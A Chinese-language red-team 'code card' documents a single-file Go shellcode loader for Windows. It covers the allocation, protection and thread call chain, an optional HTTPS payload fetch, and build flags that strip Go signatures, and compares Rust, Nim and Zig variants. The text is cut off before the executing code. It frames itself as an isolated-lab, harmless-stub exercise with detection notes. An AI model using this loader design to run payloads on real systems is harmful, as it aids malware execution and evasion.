# Go Shellcode 加载器（R-C2X-42）
语言/运行时：Go 1.22+（syscall 包） ｜ 平台与架构：Windows 10/11 x64（可在隔离环境以 `GOOS=windows GOARCH=amd64` 交叉编译） ｜ 依赖与版本：Go 1.22+ 标准库（`syscall`、`crypto/tls`、`crypto/x509`、`encoding/json`、`net/http`、`net/url`、`unsafe` 等）、Windows 内置 `kernel32.dll`；无第三方包 ｜ 前提与权限：已授权隔离靶场、自备无害测试桩字节（如 `31 C0 C3`）、当前用户运行权限；仅当前进程、不跨进程、不需管理员、不写注册表与服务 ｜ 动作：四层占位符解析 → 文件/回环 HTTPS URL 读取字节与 16 MiB 上限校验 → `VirtualAlloc(RWX 或 RW)` → 复制 → `FlushInstructionCache` → `VirtualProtect(RX)` → `syscall.Syscall6` 调用 `CreateThread` → `WaitForSingleObject` → 清零并 `VirtualFree` → `--selftest` 只读校验输入与大小 → 句柄与缓冲清理 ｜ 占位符：`<CONFIG_FILE>`、`<LOG_LEVEL>`、`<LOG_FILE>`、`<SHELLCODE_FILE>`、`<SHELLCODE_URL>`（可选） ｜ 证据状态：文档核对

## 用途与边界

本卡对应清单行 R-C2X-42，给出一个完整自包含、可直接交叉编译的单文件 Go 加载器，用来在**自有隔离靶场的当前进程内**验证 Go 侧 Win32 调用链、调度器行为与静态特征：配置合并 → 取字节 → `VirtualAlloc(RW)` 或 `VirtualAlloc(RWX)` → 复制 → `FlushInstructionCache` → `VirtualProtect(RX)` → `CreateThread` → `WaitForSingleObject` → `VirtualFree`。输入限定为**自备无害测试桩字节**，例如 `31 C0 C3`（`xor eax, eax; ret`，线程退出码 0），不提供真实恶意载荷、真实 C2 地址、凭据、密钥、第三方规避部署步骤或把加载器送进他人进程的手段。

- 只在自有隔离靶场、自有测试虚拟机或自建进程内运行；不注入其他进程，不 patch `ntdll.dll`/EDR 模块，不关闭 ETW/AMSI，不写注册表、服务与计划任务，不对第三方软件投毒，不伪造签名。
- 只存源码，不提交编译产物、样例 `.bin` 或 `.exe`。`<SHELLCODE_FILE>` 与 `<SHELLCODE_URL>` 的默认值只指向工作目录内靶场路径或本机回环测试端点。
- `--selftest` 只按四层优先级合并配置、读取输入并检查大小与摘要前缀，不调用 `VirtualAlloc`/`VirtualProtect`/`CreateThread`/`WaitForSingleObject`/`VirtualFree`，不分配可执行页，不创建线程。它不是安全沙箱：输入仍须是自备无害测试桩。
- 占位符、四层注入优先级、JSON Lines 日志字段、退出码 0–4 与错误短码按 [代码卡组装公共约定](../../../../../项目文档/代码卡组装/公共约定.md)（R-C2X-D02）；卡头、代码单元与收尾四节按 [数据契约](../../../../../项目文档/数据契约.md)「代码卡」一节；写法与注释按 [写作规范](../../../../../项目文档/写作规范.md)。清单行见 [RED-C2X-HANDOFF.md](../../../../../RED-C2X-HANDOFF.md) 与 [免杀与终端规避代码卡 README](../README.md)。
- 本卡与 RW/RWX 页权限的 Linux 对照见 [虚拟内存与执行权限](../../../../二进制/漏洞利用与开发/Shellcode命令卡/内存保护.md)。Rust/Nim/Zig 并列变体见 R-C2X-188–190（[免杀与终端规避代码卡 README](../README.md) `loader/multi/` 节），本卡不替代其工具链说明。
- 证据状态为「文档核对」：仅静态撰写与核对，本机未交叉编译、未运行、未采集事件，不写成「靶场实测」。

## 调用链关键约定与易错点

1. **`syscall.NewLazyDLL("kernel32.dll").NewProc(...)` 的解析与 `Call` 返回值语义**。`NewLazyDLL` 不立即加载 DLL，首次 `LazyProc.Find()` 或 `Call()` 才经 `LoadLibraryExW`/`GetProcAddress` 解析导出；源码在 `loadWin32API` 中显式对 `VirtualAlloc`/`VirtualProtect`/`CreateThread`/`WaitForSingleObject`/`VirtualFree` 等导出调用 `Find()`，任一缺失按 `E_NOT_FOUND`（退出码 1）返回，而 `--selftest` 不触发这一步。`LazyProc.Call(args ...uintptr)` 返回 `(r1, r2 uintptr, lastErr error)`，底层是 `syscall.SyscallN`：在 Windows 上 `lastErr` 会封装调用后读取的 `GetLastError()`，**成功时也可能带非 0 的陈旧 LastError**，因此不能只看 `lastErr != nil` 判失败。`VirtualAlloc`、`CreateThread` 以 `r1 == 0` 判失败，`VirtualProtect`、`FlushInstructionCache`、`VirtualFree`、`CloseHandle` 以 `r1 == 0` 判失败；失败后**立刻**调用 `syscall.GetLastError()` 取值，不能先写日志（日志的 `WriteFile` 会覆盖线程 last-error）。清单行要求 `syscall.Syscall` 调用 `CreateThread`：Go 的 `syscall.Syscall` 只接受 3 个参数，`CreateThread` 在 x64 下有 6 个参数，故必须用同系列的 `syscall.Syscall6(proc.Addr(), 6, ...)`；`Addr()` 返回已解析的函数地址，`6` 为参数个数。

2. **RW→RX 与 RWX 的页差异、`VirtualProtect` 与 `FlushInstructionCache`**。默认 `--mode rw-rx`：`VirtualAlloc(0, len, MEM_COMMIT|MEM_RESERVE, PAGE_READWRITE)` 得到私有 RW 页 → 复制测试桩 → `VirtualProtect(addr, len, PAGE_EXECUTE_READ, &oldProtect)` 翻转为 RX → `FlushInstructionCache(GetCurrentProcess(), addr, len)`。`--mode rwx` 直接用 `PAGE_EXECUTE_READWRITE` 分配，复制后仅做 `FlushInstructionCache`，不调用 `VirtualProtect`。`VirtualProtect` 的第 4 个参数 `lpflOldProtect` 必须指向可写 DWORD，不能传 NULL；保护以页粒度生效，即使测试桩只有 3 字节，也占用至少一个 4 KiB 私有页。自修改/自解码桩在 RX 页回写自身会触发访问违例，才需要 RWX（见 [虚拟内存与执行权限](../../../../二进制/漏洞利用与开发/Shellcode命令卡/内存保护.md) 的权限对照）。x64 上指令缓存通常与数据缓存一致，`FlushInstructionCache` 在部分平台是空操作，但保留它是 Win32 写入代码后的契约要求。`VirtualFree` 用 `MEM_RELEASE` 时 `dwSize` 必须为 0；RX 页不可写，源码在释放前先把 RW→RX 模式改回 `PAGE_READWRITE`，再把页清零，最后释放。

3. **`CreateThread` 参数与 Go 运行时调度器的关系**。`CreateThread(NULL, 0, addr, NULL, 0, NULL)`：默认安全属性（句柄不可继承）、默认栈大小、入口地址为可执行页起始地址、无线程参数、创建后立即运行、不需要线程 ID。此处创建的是**本进程内**线程，不是 `CreateRemoteThread`，因此 Sysmon 8 通常不会记录。调用进入 `syscall.Syscall6` 时，Go 运行时执行 `entersyscall`：当前 OS 线程（M）从 P 上脱离并标记为系统调用中，调度器不会抢占或复用它去跑其他 goroutine；`WaitForSingleObject(h, INFINITE)` 会一直阻塞这一条 OS 线程，直到载荷线程退出。由此产生三条约束：必须在等待返回后才清零并 `VirtualFree`，提前释放会造成执行页 use-after-free；不要在大量 goroutine 中并发执行本加载器，每条阻塞调用都会占住一个 OS 线程；不要把该 goroutine 当作可随时调度的工作单元，等待期间 `runtime` 会按需另起 M 维持其他 goroutine。等待返回 `WAIT_OBJECT_0` 后可用 `GetExitCodeThread` 读取线程 32 位退出码（`31 C0 C3` 对应 0），退出码非 0 只记日志，不改变加载器的 `rc=0`。

4. **`<SHELLCODE_URL>` 仅本机/隔离测试端点，强制 TLS 与大小上限**。仅 `--source http` 使用；源码校验 `https`、禁止 `user:pass@`、query 与 fragment、拒绝重定向（`CheckRedirect` 返回 `http.ErrUseLastResponse`）、主机名须为回环/私网 IP（`IsLoopback`/`IsPrivate`）或 `localhost`/`.test` 测试域；推荐直接用 IP 字面量，域名形式存在 DNS 重绑定风险。`http.Transport` 保持 `InsecureSkipVerify=false`，使用系统根证书与 TLS 1.2+，自签靶场证书须由实验主机信任，不提供跳过校验的开关。先检查 `Content-Length`，再用 `io.LimitReader(body, 16*1024*1024+1)` 流式读取并复验，避免声明长度缺失时无界缓冲；上限取 D02 第 2.4 节 `<SHELLCODE_FILE>` 的 16 MiB，且最小 1 字节。TLS 校验失败归 `E_VERIFY`（3），连接/读写失败归 `E_NET`（2），超时归 `E_TIMEOUT`（2），URL 与大小约束违例归 `E_ARG`（1）。日志 `remote_addr` 只写 `IP:端口`，不写 URL、查询串与响应体。

5. **交叉编译、`-ldflags` 与 Go 静态特征**。`GOOS=windows GOARCH=amd64 CGO_ENABLED=0 go build` 无需 MSVC/Windows SDK，Linux/macOS/Windows 宿主均可产出 PE32+。`CGO_ENABLED=0` 下 Go 静态链接自身运行时（调度器、GC、网络与异常展开），常见产物约 1.5–2 MiB 起，明显大于同等 Zig/C 加载器；`-ldflags "-s -w"` 去符号表与 DWARF，`-ldflags "-buildid="` 清空 Go 构建 ID（Go 1.18+ 支持），`-trimpath` 去掉编译机源码绝对路径，`-ldflags "-X main.<var>=<value>"` 可按 D02 第 6.2 节注入构建期默认值。这些开关减少静态线索，但**不消除 Go 运行时痕迹**：`go1.xx` 版本串、`runtime.` 相关字符串与 `go version -m <exe>` 可读的模块信息仍可能残留；构建 ID 在 PE 中的具体存放节/资源形式随 Go 版本变化，**写卡时回填**。导入表方面，Go 原生构建的导入以 `kernel32.dll`/`ntdll.dll` 的运行时函数为主（如 `LoadLibraryExW`、`GetProcAddress`、`GetLastError`、`ExitProcess`、`QueryPerformanceCounter`），而 `VirtualAlloc`/`VirtualProtect`/`CreateThread`/`WaitForSingleObject`/`VirtualFree` 因 `NewLazyDLL` 走运行时解析，通常以明文 ASCII 字符串留在 `.rdata`，**不必然出现在导入表**；因此「导入表精简」不等于没有 API 名称字符串。PDB 路径方面：`CGO_ENABLED=0` 的纯 Go 构建不生成 PDB，PE 中一般无 CodeView PDB 路径；使用 CGO、外部链接器或第三方打包工具时可能出现 PDB 引用，需按实际构建链核对。综合异常特征是「体积偏大 + 导入表项数少 + 运行时字符串/节区布局符合 Go + 构建 ID 或符号被有意清空」。

6. **与 Rust/Nim/Zig 变体（R-C2X-188–190）对照**。四张卡都是「分配 → 复制 → 改保护或直接 RWX → 建线程 → 等待」的同族实现，差别在工具链残留与运行时体积：

| 编号 | 语言与构建 | 体积与导入表特征 | 典型静态残留 | 与 Go 卡的判读差异 |
| --- | --- | --- | --- | --- |
| R-C2X-42（本卡） | Go 1.22+，`GOOS=windows GOARCH=amd64 CGO_ENABLED=0 go build -trimpath -ldflags="-s -w -buildid="` | 体积最大（含静态运行时）；IAT 以 Go 运行时导入为主，加载 API 多为 `.rdata` 明文串 | `go1.xx` 版本串、`runtime.` 字符串、构建 ID（未清空时）、Go 节区布局；纯 Go 构建一般无 PDB 路径 | 即使去掉符号与构建 ID，体积与运行时字符串仍指向 Go；`syscall.Syscall6` 阻塞期间锁定 OS 线程 |
| R-C2X-188 | Rust 1.75+，`windows` crate，`cargo build --release`（`lto=true, strip=true`） | 体积偏大但通常小于 Go；IAT 精简 | `rustc` 版本串与 `/rustc/` 源路径、`core::panicking`、`.rdata` 中 `src\main.rs`、新版可能含 `.rustc` 节 | 无 Go 调度器与 GC 字符串；panic 格式化串与源路径是 Rust 侧主线索 |
| R-C2X-189 | Nim 2.0+、`winim`、MinGW C 后端，`nim c -d:release --app:gui --opt:size --passL:-s` | 含 GC 与标准库，体积大；IAT 含 `VirtualAlloc`/`VirtualProtect`/`CreateThread` | `NimMain`/`nimFrame`/`nimGC` 符号（未 strip）、`Nim` 版本与编译器路径、`--app:gui` 无控制台子系统 | 动态 CRT/MinGW 依赖与 Nim 符号/字符串；不走 Go 的延迟解析 |
| R-C2X-190 | Zig 0.13+，`zig build-exe -O ReleaseSmall -target x86_64-windows -fstrip` | 体积最小、IAT 最少；`@embedFile` 字节落在 `.rodata` | `zig`/`std` panic 字符串与 `.zig` 路径、未去调试信息时的 PDB 路径 | 高熵 `.rodata` 块 + 极少符号与导入；与 Go 的大体积运行时形成明显反差 |

7. **`--selftest` 的只读边界**。它只做四件事：按四层优先级合并并校验配置；按 `<SOURCE>` 从文件或回环 HTTPS 读取 1 B–16 MiB 的输入；计算长度与 SHA-256 前 8 位十六进制并输出 JSON Lines；清零输入缓冲后退出 0（或按校验失败返回对应退出码）。它不调用 `loadWin32API`，不分配任何内存页，不创建线程，也不修改文件系统；HTTP 分支的 GET 属于只读输入检查，仍受 TLS、端点与大小上限约束。因此 `--selftest` 可用于在隔离宿主机上先核对参数与输入边界，但不能验证 Win32 调用链是否成功。

8. **错误码、日志与脱敏**。进程退出码与日志 `rc` 取 D02 第 5.1 节 `0`–`4`，短码写在 `err` 字符串；Win32 失败按 `ERROR_ACCESS_DENIED(5)`/`ERROR_INVALID_HANDLE(6)` → `E_PERM`(4)、`ERROR_INVALID_PARAMETER(87)` → `E_ARG`(1)、其余（如 `ERROR_NOT_ENOUGH_MEMORY(8)`、`ERROR_COMMITMENT_LIMIT(1455)`）→ `E_INTERNAL`(2) 归类。日志只写 stderr，可选追加 `<LOG_FILE>`；写 `<LOG_FILE>` 失败只额外记 WARN，不覆盖主错误码。载荷只记字节数与 SHA-256 前 8 位，不打印内容；不写真实地址、凭据与密钥。

9. **`syscall` 包的依赖边界**。Go 的 `syscall` 包已冻结，新代码通常改用 `golang.org/x/sys/windows`；本卡按清单行限定用标准库 `syscall` 且零第三方依赖，因此 Windows 版本兼容性以目标系统 `kernel32.dll` 导出与 Go 官方 Windows 支持矩阵为准。`--selftest` 逻辑虽不含 Win32 调用，但整个源文件面向 `GOOS=windows` 编译，不保证在 Linux 宿主用 `go run` 直接构建。

## 配置占位符与日志

四层注入优先级按 D02 第 3.2 节：`命令行参数 > CSKF_* 环境变量 > JSON 配置文件字段 <name> > 编译期默认宏 CSKF_<NAME>_DEFAULT`。`<CONFIG_FILE>` 入口按 `--config > CSKF_CONFIG > ./cskf.json` 解析；显式指定但不存在按 `E_NOT_FOUND`（退出码 1），默认路径不存在则跳过文件层。JSON 顶层须为 UTF-8 无 BOM 对象，语法错误、重复键、顶层非对象或已知字段类型不符按 `E_JSON`/`E_VERIFY`（退出码 3），未知字段忽略并在 `WARN` 记一次数量（不打印字段名与值）。

| 占位符 | 类型与默认值 | JSON 字段 | 环境变量 | 命令行参数 | 用途与约束 |
| --- | --- | --- | --- | --- | --- |
| `<CONFIG_FILE>` | path，`./cskf.json` | —（入口） | `CSKF_CONFIG` | `--config` | ≤260 字符，≤1 MiB；显式指定且不存在报 `E_NOT_FOUND` |
| `<LOG_LEVEL>` | enum，`INFO` | `log_level` | `CSKF_LOG_LEVEL` | `--log-level` | `DEBUG`/`INFO`/`WARN`/`ERROR` |
| `<LOG_FILE>` | path，`""` | `log_file` | `CSKF_LOG_FILE` | `--log-file` | 非空时同时以 UTF-8 无 BOM 追加写，默认只写 `stderr` |
| `<SHELLCODE_FILE>` | path，`./payload/shellcode.bin` | `shellcode_file` | `CSKF_SHELLCODE_FILE` | `--shellcode-file` | 1 B–16 MiB 自备测试桩；相对路径不得含 `..` 越出工作目录 |
| `<SHELLCODE_URL>` | url，`""`（可选） | `shellcode_url` | `CSKF_SHELLCODE_URL` | `--shellcode-url` | 仅 `--source http` 使用；`https`、回环/私网/`.test`、无 query/userinfo、16 MiB 上限 |

`--source <file|http>`、`--mode <rw-rx|rwx>`、`--selftest`、`--help` 为本卡命令行开关，不新增尖括号占位符；前两项也按同一四层顺序读 `CSKF_SOURCE`/`source`、`CSKF_MODE`/`mode`，默认 `file` 与 `rw-rx`。配置示例只放回环与靶场路径，不含真实地址、令牌或凭据：

```json
{
  "log_level": "INFO",
  "log_file": "",
  "source": "file",
  "mode": "rw-rx",
  "shellcode_file": "./payload/shellcode.bin",
  "shellcode_url": ""
}
```
条件：仅作字段与格式示例，配置只放回环与靶场路径，不含真实地址、令牌或凭据；实际使用时按四层优先级注入自备无害测试桩路径，用完删除，不提交入库。
检测/噪声：读取配置文件本身不产生系统遥测；未知字段只在 `WARN` 记一次计数，不打印字段名与字段值。

退出码取 D02 第 5.1 节分类值 `0`–`4`，进程退出码与日志 `rc` 数值一致，短码用 `err` 字符串传递：

| 退出码 | 短码 | 本卡触发条件 |
| --- | --- | --- |
| 0 | `E_OK` | 配置与输入校验通过；载荷线程正常退出（`WAIT_OBJECT_0`），或 `--selftest` 只读校验完成 |
| 1 | `E_ARG` / `E_NOT_FOUND` | 未知参数或缺值、枚举/路径/URL 越界、空输入或 >16 MiB、显式 `--config` 或 `<SHELLCODE_FILE>` 不存在、`kernel32.dll` 导出解析失败、Win32 返回 `ERROR_INVALID_PARAMETER(87)` |
| 2 | `E_NET` / `E_TIMEOUT` / `E_INTERNAL` | HTTPS 连接被拒/DNS 失败/重置、请求或读取超时、`WaitForSingleObject` 返回 `WAIT_FAILED`、其他未分类 Win32 失败与文件读失败 |
| 3 | `E_JSON` / `E_VERIFY` | JSON 语法错误、UTF-8 BOM、非法 UTF-8、重复键、顶层非对象、字段类型不符、TLS 证书不受信任或主机名不匹配、HTTP 非 200 |
| 4 | `E_PERM` | 读 `<CONFIG_FILE>`/`<SHELLCODE_FILE>`、写 `<LOG_FILE>` 被拒；`VirtualAlloc`/`VirtualProtect`/`CreateThread`/`VirtualFree` 返回 `ERROR_ACCESS_DENIED(5)` 或 `ERROR_INVALID_HANDLE(6)` |

日志写到 `stderr`（可选同步追加 `<LOG_FILE>`），每行为 UTF-8 无 BOM 的 JSON Lines，行尾 `\n`，单条 ≤4 KiB；固定字段每行必出，可选字段不适用时省略，不写 `null`。脱敏按 D02 第 4.3 节：载荷只记字节数与 SHA-256 前 8 位十六进制；`remote_addr` 只记 `IP:端口`；错误文本去掉换行并截断到 256 字符。

| 字段 | 类型 | 含义 |
| --- | --- | --- |
| `ts` | string | RFC 3339 UTC 毫秒时间戳，带 `Z` |
| `level` | string | `DEBUG`/`INFO`/`WARN`/`ERROR`，按 `<LOG_LEVEL>` 过滤 |
| `component` | string | 固定 `go-shellcode-loader` |
| `event` | string | 小写点分事件名，如 `config.merged`、`bytes.read`、`bytes.digest`、`mem.alloc.rw`、`mem.alloc.rwx`、`mem.protect.rx`、`thread.create`、`thread.wait`、`mem.cleanup`、`selftest.input` |
| `session_id` | string | 固定 `""`（本卡无会话上下文） |
| `task_id` | string | 固定 `""` |
| `rc` | integer | 本条事件结果码，`0`–`4` |
| `msg` | string | 单行短句，≤256 字符 |
| `err` | string | 可选，短码加简短原因 |
| `remote_addr` | string | 可选，仅 `IP:端口` |
| `bytes` | integer | 可选，本次读取或分配的载荷字节数（`0` 允许） |
| `duration_ms` | integer | 可选，非负整数 |

示例（示意结构，不含真实输入）：

```jsonl
{"ts":"2026-12-22T08:00:00.123Z","level":"INFO","component":"go-shellcode-loader","event":"bytes.read","session_id":"","task_id":"","rc":0,"msg":"shellcode bytes read","bytes":3}
{"ts":"2026-12-22T08:00:00.140Z","level":"INFO","component":"go-shellcode-loader","event":"thread.wait","session_id":"","task_id":"","rc":0,"msg":"shellcode thread exited (WAIT_OBJECT_0, thread exit code=0)"}
```

条件：仅在已授权隔离靶场、自有进程内使用；输入为自备无害测试桩字节（如 `31 C0 C3`），`<SHELLCODE_URL>` 仅指向本机/隔离测试端点且须启用 TLS；`--selftest` 只读校验输入与大小，不执行、不分配可执行页。
检测/噪声：Sysmon 1（ProcessCreate，含 `CommandLine`）；本地 `CreateThread` 通常不产生 Sysmon 8，跨进程改造变体才可见 Sysmon 8/10；私有 RW→RX 或 RWX 页与 Go 编译器产物特征（体积、导入表、构建 ID、PDB 路径）；ATT&CK T1620/T1027（T1055/T1106 仅作家族对照）。
构建：`GOOS=windows GOARCH=amd64 CGO_ENABLED=0 go build -trimpath -ldflags="-s -w -buildid=" -o GoShellcode加载器.exe GoShellcode加载器.go`（Go 1.22+；D02 第 8 节基线 1.22+，2026-12-22 官方核对 go1.27.5 / go1.26.12；源码仅用标准库，交叉编译无需 Windows SDK；不提交 `.exe` 与 `.bin`）。

## 代码单元

源码按职责分为 10 段，下方每段依次给出解析、代码块与条件/检测说明；各段按源码顺序拼合（去掉各块首行段标注注释）即得 `GoShellcode加载器.go`。

### 1. 文件头、导入、Win32 常量与全局配置/日志结构

本段给出 `GoShellcode加载器.go` 的编译边界、标准库导入、x64 Win32 内存与等待常量、16 MiB/1 MiB 两个大小上限、编译期默认宏以及 `config`/`jsonLog`/`logger` 三个核心结构。它只做编译期声明与默认值兜底，不执行任何系统调用；默认值在四层配置合并中优先级最低，正式运行由命令行、`CSKF_*` 环境变量或 JSON 显式提供。

```go
// GoShellcode加载器.go 第 1/10 段：文件头、导入、Win32 常量与全局配置/日志结构
// R-C2X-42 Go Shellcode 加载器（单文件、自包含、仅 Go 1.22+ 标准库）
// 用途：在自有隔离靶场当前进程内验证 VirtualAlloc(RW 或 RWX) → 复制自备无害
//       测试桩 → FlushInstructionCache → VirtualProtect(RX，仅 rw-rx) →
//       syscall.Syscall6 调用 CreateThread → WaitForSingleObject → 清零并 VirtualFree。
// 输入：自备无害测试桩（如 31 C0 C3 = xor eax,eax; ret），来源为 <SHELLCODE_FILE>
//       或仅本机/隔离测试端点的 <SHELLCODE_URL>（HTTPS）。
// 输出：stderr 的 JSON Lines 日志（D02 字段）与退出码 0-4；可选追加 <LOG_FILE>。
// 编译：GOOS=windows GOARCH=amd64 CGO_ENABLED=0 go build -trimpath
//       -ldflags="-s -w -buildid=" -o GoShellcode加载器.exe GoShellcode加载器.go
// 边界：仅当前进程、仅自备测试桩；不跨进程、不写注册表与服务、不改 ETW/AMSI；
//       不硬编码真实地址/令牌/凭据；不提交二进制。
// --selftest：只读合并配置、读取输入并校验长度/摘要前缀，不调用 Win32 内存或线程 API。
// package main 声明可执行文件入口包；全部实现位于单个 Go 源文件，零第三方依赖。
package main

// 导入均为 Go 1.22+ 标准库：bytes 负责 BOM 检测与 JSON 解码流，crypto/sha256 计算摘要，
// crypto/tls 与 crypto/x509 约束 HTTPS 版本并识别证书校验错误，encoding/hex 输出摘要前缀，
// encoding/json 承担日志序列化与配置 Token 流解析，errors 用于错误分类与类型断言，
// flag 解析命令行开关，fmt 生成错误文本与用法，io 提供 Discard/LimitReader/EOF，
// net 与 net/http/net/url 实现回环靶场地址校验与 HTTPS 读取，os 读写文件/环境变量/stderr，
// path/filepath 检查相对路径越界，runtime 保证清零不被优化掉，strings 做文本脱敏与大小写归一，
// syscall 提供 kernel32.dll 延迟解析与 Syscall6，time 控制超时与耗时统计，
// unicode/utf8 校验配置 UTF-8，unsafe 将页地址转为可写字节切片。
import (
	"bytes"
	"crypto/sha256"
	"crypto/tls"
	"crypto/x509"
	"encoding/hex"
	"encoding/json"
	"errors"
	"flag"
	"fmt"
	"io"
	"net"
	"net/http"
	"net/url"
	"os"
	"path/filepath"
	"runtime"
	"strings"
	"syscall"
	"time"
	"unicode/utf8"
	"unsafe"
)

// Win32 常量（x64）：memCommit/memReserve/memRelease 分别对应 VirtualAlloc 的提交/保留
// 与 VirtualFree 的整体释放；三个 page* 为页保护标志；infinite 用于无限等待，
// waitObject0 表示句柄已发信号，waitFailed 与 infinite 同为 0xFFFFFFFF 但按返回值语境解释；
// currentProcess 是 GetCurrentProcess() 的伪句柄，调用后不需要也不应 CloseHandle；
// 两个上限分别来自 D02 第 2.4 节对 <SHELLCODE_FILE>(16 MiB) 与 <CONFIG_FILE>(1 MiB) 的约束。
const (
	memCommit, memReserve, memRelease = 0x1000, 0x2000, 0x8000
	pageReadWrite, pageExecuteRead, pageExecuteReadWrite = 0x04, 0x20, 0x40
	infinite, waitObject0, waitFailed = 0xFFFFFFFF, 0x00000000, 0xFFFFFFFF
	currentProcess = ^uintptr(0)
	maxShellcodeBytes = 16 * 1024 * 1024 // D02 第 2.4 节 <SHELLCODE_FILE> 上限 16 MiB
	maxConfigBytes = 1 << 20             // D02 第 2.4 节 <CONFIG_FILE> 上限 1 MiB
	componentName = "go-shellcode-loader"
)

// 编译期默认值：-ldflags "-X main.defaultShellcodeFile=..." 可覆盖（D02 第 6.2 节）。
// 七个变量是四层优先级的最底层兜底；logFile 与 shellcodeURL 默认为空串表示未启用。
var (
	defaultConfigPath, defaultLogLevel, defaultLogFile = "./cskf.json", "INFO", ""
	defaultShellcodeFile, defaultShellcodeURL = "./payload/shellcode.bin", ""
	defaultSource, defaultMode = "file", "rw-rx"
)

// config 保存四层合并并校验后的运行选项：五个占位符与两个非占位符开关枚举；
// unknownFields 只累计 JSON 未识别字段的数量，不保存字段名与值以防配置原文进入日志；
// selftest/help 决定分派到只读自检、用法打印还是 Win32 执行路径。
type config struct {
	configPath, logLevel, logFile, shellcodeFile, shellcodeURL string // 五个占位符的合并结果
	source, mode string // file|http、rw-rx|rwx（命令行开关，非尖括号占位符）
	unknownFields int   // JSON 未知字段计数，只记数量不记名称
	selftest, help bool
}

// D02 第 4.1 节固定字段每行必出；可选字段 omitempty，bytes 用指针以便输出 0。
// Err/RemoteAddr/DurationMS 不适用时省略且不写 null；msg 与 err 由 oneLine 截断到 ≤256 字符。
type jsonLog struct {
	TS         string `json:"ts"`
	Level      string `json:"level"`
	Component  string `json:"component"`
	Event      string `json:"event"`
	SessionID  string `json:"session_id"`
	TaskID     string `json:"task_id"`
	RC         int    `json:"rc"`
	Msg        string `json:"msg"`
	Err        string `json:"err,omitempty"`
	RemoteAddr string `json:"remote_addr,omitempty"`
	Bytes      *int   `json:"bytes,omitempty"`
	DurationMS *int64 `json:"duration_ms,omitempty"`
}

// logger 保存日志过滤阈值与可选日志文件句柄：level 由 levelRank 得出；
// file 为 nil 时只写 stderr，非 nil 时同步追加写 <LOG_FILE>，追加失败只被忽略不改变主退出码。
type logger struct { level int; file *os.File }
```
条件：见卡头前提；本段另需 Go 1.22+ 与 `GOOS=windows GOARCH=amd64 CGO_ENABLED=0` 交叉编译环境，可用 `-ldflags "-X main.<var>=<value>"` 覆盖七个编译期默认值，它们仅作占位兜底。
检测/噪声：无独立行为，随主流程（配置合并、执行链路与 `--selftest`）触发；本段只有编译期常量、导入与类型声明，不产生文件、进程或网络事件。

### 2. 日志级别、时间戳与 JSON Lines 输出

本段实现 `logger` 的全部方法：`levelRank`/`utcNow`/`intPtr`/`durPtr` 提供级别阈值、RFC 3339 UTC 毫秒时间与可选整数字段指针；`oneLine` 把 `msg`/`err` 压成单行并按 rune 截断；`emit` 序列化 JSON Lines 写 `stderr` 并可选追加 `<LOG_FILE>`，`info`/`warn`/`fail`/`close` 为固定级别封装，`newLogger` 打开可选日志文件。日志写失败不改变主流程退出码，但 `emit` 内部的 `WriteFile` 会覆盖线程 last-error，故 Win32 失败必须先取 `GetLastError()`。

```go
// GoShellcode加载器.go 第 2/10 段：日志级别、时间戳与 JSON Lines 输出
// levelRank：把日志级别字符串映射为过滤序号。输入 s 为配置值或固定级别常量；
// 返回 DEBUG=0、INFO=1、WARN=2、ERROR=3，未知字符串按 INFO(1) 兜底，无失败分支。
// 注意 validateConfig 会另行拒绝非法 <LOG_LEVEL>，此处兜底只用于直接构造的 logger。
func levelRank(s string) int {
	switch s { case "DEBUG": return 0; case "INFO": return 1; case "WARN": return 2; case "ERROR": return 3; default: return 1 }
}
// utcNow：生成 D02 要求的 RFC 3339 UTC 毫秒时间戳（YYYY-MM-DDTHH:MM:SS.mmmZ）。
// 输入为系统当前时间，返回固定 UTC 的字符串；不依赖本地时区，无失败分支。
func utcNow() string { return time.Now().UTC().Format("2006-01-02T15:04:05.000Z") }
// intPtr：把 int 转为指针，供 jsonLog.Bytes 的 omitempty 使用，使 bytes=0 也能输出而非被省略。
// 输入 v，返回指向副本的地址；副本逃逸到堆，生命周期由调用方序列化期间持有。
func intPtr(v int) *int { return &v }
// durPtr：把 time.Duration 转为毫秒指针供 jsonLog.DurationMS 使用；
// 输入 d，返回非负毫秒数指针（负值归零），避免计时异常时输出负 duration_ms。
func durPtr(d time.Duration) *int64 { ms := d.Milliseconds(); if ms < 0 { ms = 0 }; return &ms }

// oneLine：把任意文本压成单行并按 rune 截断，用于 msg/err 的脱敏。
// 输入 s 与最大 rune 数 max，返回将 CR/LF/TAB 替换为空格、长度 ≤max 的字符串；
// 按 rune 而非字节截断以避免破坏 UTF-8 多字节字符，无失败分支。
func oneLine(s string, max int) string {
	s = strings.Map(func(r rune) rune { if r == '\r' || r == '\n' || r == '\t' { return ' ' }; return r }, s) // 把换行与制表符改为空格，防止 JSON Lines 断行
	if r := []rune(s); len(r) > max { return string(r[:max]) } // 超长时按 Unicode 码点截断，避免切碎多字节序列
	return s // 长度合规则原样返回
}

// emit：按 D02 第 4 节写一行 JSON Lines 到 stderr，可选同步追加 <LOG_FILE>；无返回值。
// 输入 level（级别名）、event（事件名）、rc（0..4）、msg 与可选 errText/remoteAddr/nbytes/dur；
// 失败分支：级别低于阈值直接返回；json.Marshal 失败返回；两次 Write 的失败均忽略，不改退出码。
// 内部写文件会覆盖线程 last-error，Win32 失败路径必须在调用 emit 前取 GetLastError()。
func (l *logger) emit(level, event string, rc int, msg, errText, remoteAddr string, nbytes *int, dur *int64) {
	if levelRank(level) < l.level { return } // 级别过滤：低于阈值的事件直接丢弃，不序列化也不写文件
	line, err := json.Marshal(jsonLog{ // 组装 D02 固定字段与可选字段，用标准库保证 JSON 转义正确
		TS: utcNow(), Level: level, Component: componentName, Event: event, // ts/level/component/event 每行必出
		SessionID: "", TaskID: "", RC: rc, Msg: oneLine(msg, 256), // 会话与任务固定空串；msg 压单行并截断
		Err: oneLine(errText, 256), RemoteAddr: remoteAddr, Bytes: nbytes, DurationMS: dur, // 可选字段不适用时由 omitempty 省略
	})
	if err != nil { return } // 序列化失败时静默放弃本条日志，不影响主流程
	line = append(line, '\n') // 补行尾换行，保证一条事件一行 JSON
	_, _ = os.Stderr.Write(line) // 始终写 stderr；写失败不改变程序退出码
	if l.file != nil { _, _ = l.file.Write(line) } // 配置了 <LOG_FILE> 时同步追加，失败仅忽略
}
// info：输出 INFO(rc=0) 事件，仅携带可选 bytes/duration_ms；失败分支同 emit。
func (l *logger) info(event, msg string, nbytes *int, dur *int64) { l.emit("INFO", event, 0, msg, "", "", nbytes, dur) }
// warn：输出 WARN(rc=0) 事件并附带 errText，用于清理失败与非致命未知字段提示。
